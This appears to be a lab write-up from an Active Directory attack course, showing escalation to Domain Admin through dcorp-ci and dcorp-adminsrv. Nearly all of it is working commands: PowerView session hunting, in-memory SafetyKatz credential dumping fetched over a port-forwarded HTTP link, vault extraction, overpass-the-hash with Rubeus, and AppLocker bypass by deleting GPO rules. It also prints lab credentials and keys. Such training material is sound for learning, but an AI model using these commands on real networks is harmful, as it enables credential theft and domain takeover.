# LO7 — Domain Admin Escalation (CI Server & adminsrv)

**Category:** Domain Privilege Escalation
**Tools:** SafetyKatz, Rubeus, Loader.exe, Invoke-TheKatEx
**Target:** `dcorp-ci` → `dcorp-adminsrv` → Domain Admin

---

## 🎯 Objective

1. Identify a machine where a Domain Admin session is active
2. Compromise the machine via the `dcorp-ci` reverse shell and escalate to Domain Admin
3. Alternate path: Escalate via `dcorp-adminsrv` (derivative local admin), bypassing AppLocker

---

## 📋 Part 1 — DA Session Hunting → Escalation via dcorp-ci

### Step 1: Find DA Sessions

```powershell
# From the reverse shell on dcorp-ci (as ciadmin)
C:\AD\Tools\InviShell\RunWithRegistryNonAdmin.bat
. C:\AD\Tools\PowerView.ps1

# Hunt for domain admin sessions across the domain
Find-DomainUserLocation -UserGroupIdentity "Domain Admins"
```

### Step 2: Dump Credentials from dcorp-ci

```powershell
# On dcorp-ci — copy Loader.exe first
echo F| xcopy C:\AD\Tools\Loader.exe \\dcorp-ci\C$\Users\Public\

# Setup port forwarding (on dcorp-ci to pull tools from student VM)
netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=172.16.100.201

# Dump credentials using SafetyKatz via Loader (avoids disk writes)
C:\Users\Public\Loader.exe -path http://127.0.0.1:8080/SafetyKatz.exe sekurlsa::evasive-keys exit
```

### Step 3: Use Captured Credentials → Overpass-the-Hash

```powershell
# From student VM — spawn new process as svcadmin (DA)
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args asktgt /user:svcadmin /aes256:<AES256_HASH> /opsec /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

---

## 📋 Part 2 — DA Escalation via dcorp-adminsrv (Derivative Local Admin)

### Context

`student201` already has local admin on `dcorp-adminsrv`. Privileged service accounts (`srvadmin`, `appadmin`, `websvc`) run on this machine — their credentials can be extracted.

### Step 1: Extract Credentials from Vault (srvadmin)

```powershell
# Copy script to dcorp-adminsrv
Copy-Item C:\AD\Tools\Invoke-TheKatEx-vault-std201.ps1 \\dcorp-adminsrv.dollarcorp.moneycorp.local\c$\'Program Files'

# Connect and execute
winrs -r:dcorp-adminsrv cmd
cd "C:\Program Files"
powershell -ep bypass
.\Invoke-TheKatEx-vault-std201.ps1
```

**Result:**
```
vault::cred /patch
UserName   : dcorp\srvadmin
Credential : TheKeyUs3ron@anyMachine!
```

### Step 2: Dump LSASS Credentials (appadmin, websvc)

```powershell
# Copy Loader to adminsrv
echo F| xcopy C:\AD\Tools\Loader.exe \\dcorp-adminsrv\C$\Users\Public\

# Port forwarding on adminsrv
netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=172.16.100.201

# Dump all creds
C:\Users\Public\Loader.exe -path http://127.0.0.1:8080/SafetyKatz.exe sekurlsa::evasive-keys exit
```

**Credentials harvested:**

| User | AES256 | NTLM/RC4 |
|------|--------|----------|
| `appadmin` | `68f08715...` | `d549831a...` |
| `websvc` | `2d84a12f...` | `cc098f20...` |
| `dcorp-adminsrv$` | `82ecf869...` | `b5f45198...` |
| `srvadmin` | `145019659e...` | `a98e1822...` |

### Step 3: Disable AppLocker via GPO (if blocked)

**ACL chain:** `student201 → GenericAll → Applocked GPO → dcorp-adminsrv`

```
gpmc.msc
→ Forest → Domains → dollarcorp.moneycorp.local → Applocked → Applocker policy → Edit
→ Policies → Windows Settings → Security Settings → Application Control Policies → AppLocker → Executable Rules
→ Right-click rule → Delete
```

Force GP refresh:
```powershell
winrs -r:dcorp-adminsrv cmd
gpupdate /force
```

### Step 4: Use srvadmin/appadmin to Escalate to DA

```powershell
# From student VM — Overpass-the-Hash as svcadmin (DA)
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args asktgt /user:svcadmin /aes256:6366243a657a4ea04e406f1abc27f1ada358ccd0138ec5ca2835067719dc7011 /opsec /createnetonly:C:\Windows\System32\cmd.exe /show /ptt

# Verify DA access
winrs -r:dcorp-dc cmd
whoami
```

---

## 📌 Key Findings

| Item | Value |
|------|-------|
| DA credential found | `srvadmin` — plaintext from vault: `TheKeyUs3ron@anyMachine!` |
| svcadmin AES256 | `6366243a657a4ea04e406f1abc27f1ada358ccd0138ec5ca2835067719dc7011` |
| AppLocker bypass | Delete Executable Rule via GPO (student201 has GenericAll on GPO) |
| Escalation result | Full Domain Admin via Overpass-the-Hash with svcadmin |